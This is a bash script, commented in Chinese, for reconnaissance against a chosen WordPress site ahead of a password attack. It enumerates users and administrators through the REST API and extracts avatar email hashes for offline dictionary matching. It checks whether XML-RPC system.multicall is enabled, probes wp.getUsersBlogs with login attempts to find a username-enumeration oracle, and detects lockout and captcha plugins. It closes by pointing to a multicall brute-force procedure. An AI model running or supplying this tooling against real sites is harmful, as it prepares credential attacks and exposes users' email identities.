#!/usr/bin/env bash
# WordPress 匿名攻击面取证脚本：唯一管理员/超管标志/邮箱 hash + XML-RPC multicall 通道确认
# 用法: TARGET=shop.example.com bash wp_rest_users_avatar_xmlrpc_recon.sh
# 只读，不改目标状态；凭据尝试段落仅做单条校准，不自动跑字典。
set -u
TARGET="${TARGET:?set TARGET=host (no scheme)}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64)}"
B="https://$TARGET"
C=(curl -sS --max-time 20 -A "$UA")

echo "== 0) WP/Woo 指纹 =="
"${C[@]}" "$B/" | grep -oP '<meta name="generator" content="\K[^"]+' || echo "(no generator meta)"

echo
echo "== 1) REST users：唯一管理员 / is_super_admin / url / avatar hash =="
OUT=$("${C[@]}" "$B/wp-json/wp/v2/users?per_page=100")
echo "$OUT" | head -c 2000; echo
python3 - "$OUT" <<'PY'
import sys, json, hashlib
raw = sys.argv[1]
try:
    d = json.loads(raw)
except Exception:
    print("[!] 非 JSON：可能被 CDN 改写为首页 HTML，改试 /index.php?rest_route=/wp/v2/users")
    sys.exit(0)
for u in d if isinstance(d, list) else []:
    print(f"id={u.get('id')} slug={u.get('slug')} name={u.get('name')} "
          f"is_super_admin={u.get('is_super_admin')} url={u.get('url')}")
    for sz, url in (u.get('avatar_urls') or {}).items():
        h = url.rsplit('/', 1)[-1].split('?')[0]
        kind = {32: 'MD5', 64: 'SHA256'}.get(len(h), f'len{len(h)}')
        print(f"   avatar[{sz}] hash={h} -> 邮箱 {kind} 摘要，可离线字典比对")
        break
PY

echo
echo "== 2) REST 兜底路径 =="
"${C[@]}" -o /dev/null -w 'rest_route 版: %{http_code} %{size_download}B\n' \
  "$B/index.php?rest_route=/wp/v2/users&per_page=100"
"${C[@]}" -o /dev/null -w 'users/1:      %{http_code} %{size_download}B\n' "$B/wp-json/wp/v2/users/1"
"${C[@]}" -o /dev/null -w '?author=1:    %{http_code} %{redirect_url}\n' "$B/?author=1"

echo
echo "== 3) XML-RPC 方法表（判据含 system.multicall / wp.getUsersBlogs / pingback.ping） =="
"${C[@]}" -X POST "$B/xmlrpc.php" -H 'Content-Type: text/xml' \
  --data '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>' \
  | grep -oE '<string>(system\.multicall|wp\.getUsersBlogs|pingback\.ping|demo\.sayHello)</string>' | sort -u

echo
echo "== 4) 失败基线校准（须与不存在用户逐字节一致 = 无枚举差分） =="
probe() {
  "${C[@]}" -X POST "$B/xmlrpc.php" -H 'Content-Type: text/xml' \
    --data "<?xml version=\"1.0\"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>$1</string></value></param><param><value><string>$2</string></value></param></params></methodCall>" \
    -w '\n[HTTP %{http_code} %{size_download}B]\n'
}
probe "<USER>" "<WRONGPASS>" | tee /tmp/wp_fail_exist.txt
probe "zzq_no_such_user_$(date +%s)" "<WRONGPASS>" | tee /tmp/wp_fail_absent.txt
echo "-- 比对（相同 = 无差分）:"
cmp -s /tmp/wp_fail_exist.txt /tmp/wp_fail_absent.txt && echo "IDENTICAL" || echo "DIFFERENT -> 存在枚举 oracle"

echo
echo "== 5) wp-login 锁定/验证码面 =="
"${C[@]}" -o /dev/null -w 'wp-login.php: %{http_code} %{size_download}B\n' "$B/wp-login.php"
"${C[@]}" "$B/wp-login.php" | grep -ioE 'turnstile|recaptcha|limit-login|wordfence|login-lock' | sort -u \
  || echo "(无验证码/锁定插件痕迹)"

echo
echo "[i] multicall 批量：套用 kb code=wordpress-xml-rpc-system.multicall-批量口令爆破-含判定特征校准"